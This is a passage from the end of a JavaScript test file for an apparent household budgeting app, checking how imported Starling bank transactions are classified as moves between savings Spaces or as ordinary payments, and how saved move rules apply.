  const toSpace = (extra) => sfi("sfi-mv", "2026-12-19", 7750, "OUT", Object.assign({source: "INTERNAL_TRANSFER", counterPartyType: "PAYEE", counterPartyUid: "other-uid", counterPartyName: "Rent and bills"}, extra || {}));
  const G0 = bankEnv();
  ok("SPACEMOVE: an internal transfer named after a Space is a move to that Space", G0.c.starlingTxn_(toSpace(), "sacc-0001", {}, own, false, names).pot === "goal-rent");
  ok("SPACEMOVE: whatever Starling calls its type", G0.c.starlingTxn_(toSpace({source: "FASTER_PAYMENTS_OUT", counterPartyType: "SAVINGS_GOAL"}), "sacc-0001", {}, own, false, names).pot === "goal-rent");
  const payee = G0.c.starlingTxn_(toSpace({source: "FASTER_PAYMENTS_OUT", counterPartyType: "PAYEE"}), "sacc-0001", {}, own, false, names);
  ok("SPACEMOVE: a payment to someone else that happens to share the name stays a payment", payee && !payee.pot && payee.amount === 77.5, payee);
  ok("SPACEMOVE: \"&\" and \"and\" are the same name", G0.c.starlingSpaceKey_("Rent & bills") === "rent and bills");

  const G = bankEnv(t => {
    t.accounts.push({id: "s-od", owner: "sophie", name: "Overdraft at the other bank", kind: "credit", order: 6});
    t.settings.push({id: "sophie:bank.rule.rent and bills", person: "sophie", key: "bank.rule.rent and bills", value: "move:s-rent"});
    t.settings.push({id: "sophie:bank.rule.someone", person: "sophie", key: "bank.rule.someone", value: "move:e-bills"});
  });
  const readS = (txns) => G.c.bankApply_("sophie", {provider: "starling", accounts: [], txns: txns.map(t => Object.assign({acc: "sacc-0001", pending: false, declined: false, reversed: false, card: false, pot: "", load: false, category: "general"}, t))}, "2026-10-01", []);
  const tx = id => rows(G, "transactions").find(r => r.bankId === id);
  readS([{id: "sfi-r1", date: "2026-12-19", amount: 77.5, name: "rent and bills"}, {id: "sfi-r2", date: "2026-12-19", amount: -20, name: "rent and bills"}, {id: "sfi-r3", date: "2026-12-19", amount: 12, name: "Someone"}]);
  ok("MOVERULE: the next payment by that name is the move again, with nothing to check", tx("sfi-r1").budget === "move:s-rent" && String(tx("sfi-r1").review) !== "true", tx("sfi-r1"));
  ok("MOVERULE: and money back in by that name is the move back", tx("sfi-r2").budget === "move:s-rent" && String(tx("sfi-r2").review) !== "true", tx("sfi-r2"));
  ok("MOVERULE: a rule naming your partner's account isn't used", tx("sfi-r3").budget !== "move:e-bills", tx("sfi-r3"));
  // filed on her phone as the overdraft repayment: kept as it is, read after read, and never a second payment or move
  const r0 = G.call({key: G.kS, ops: [{op: "put", table: "transactions", row: {id: tx("sfi-r3").id, budget: "move:s-od", review: false}}]});
  ok("MOVERULE: her phone can file a bank payment as a move", r0.ok !== false && tx("sfi-r3").budget === "move:s-od", r0);
  NOW += 60000; readS([{id: "sfi-r1", date: "2026-12-19", amount: 77.5, name: "rent and bills"}, {id: "sfi-r2", date: "2026-12-19", amount: -20, name: "rent and bills"}, {id: "sfi-r3", date: "2026-12-19", amount: 12, name: "Someone"}]);
  const live = rows(G, "transactions").filter(r => /^sfi-r/.test(r.bankId) && String(r.deleted) !== "true");
  ok("MOVERULE: read again, each is still one payment, filed as it was", live.length === 3 && tx("sfi-r3").budget === "move:s-od" && tx("sfi-r1").budget === "move:s-rent", live.map(r => [r.bankId, r.budget]));
  ok("MOVERULE: and the feed adds no move of its own for them", !rows(G, "moves").some(m => /sfi-r/.test(m.id)));
  const db = B.load(G.c.allTables_(), "2026-12-20");
  ok("MOVERULE: the sheet counts them as moves, not spending", db.moves.filter(m => m.fromTx).length === 3 && !db.transactions.some(x => /^sfi-r/.test(x.bankId)), db.moves.filter(m => m.fromTx));
}
console.log(fails ? fails + " failed, " + passes + " passed" : "All " + passes + " passed");
process.exit(fails ? 1 : 0);
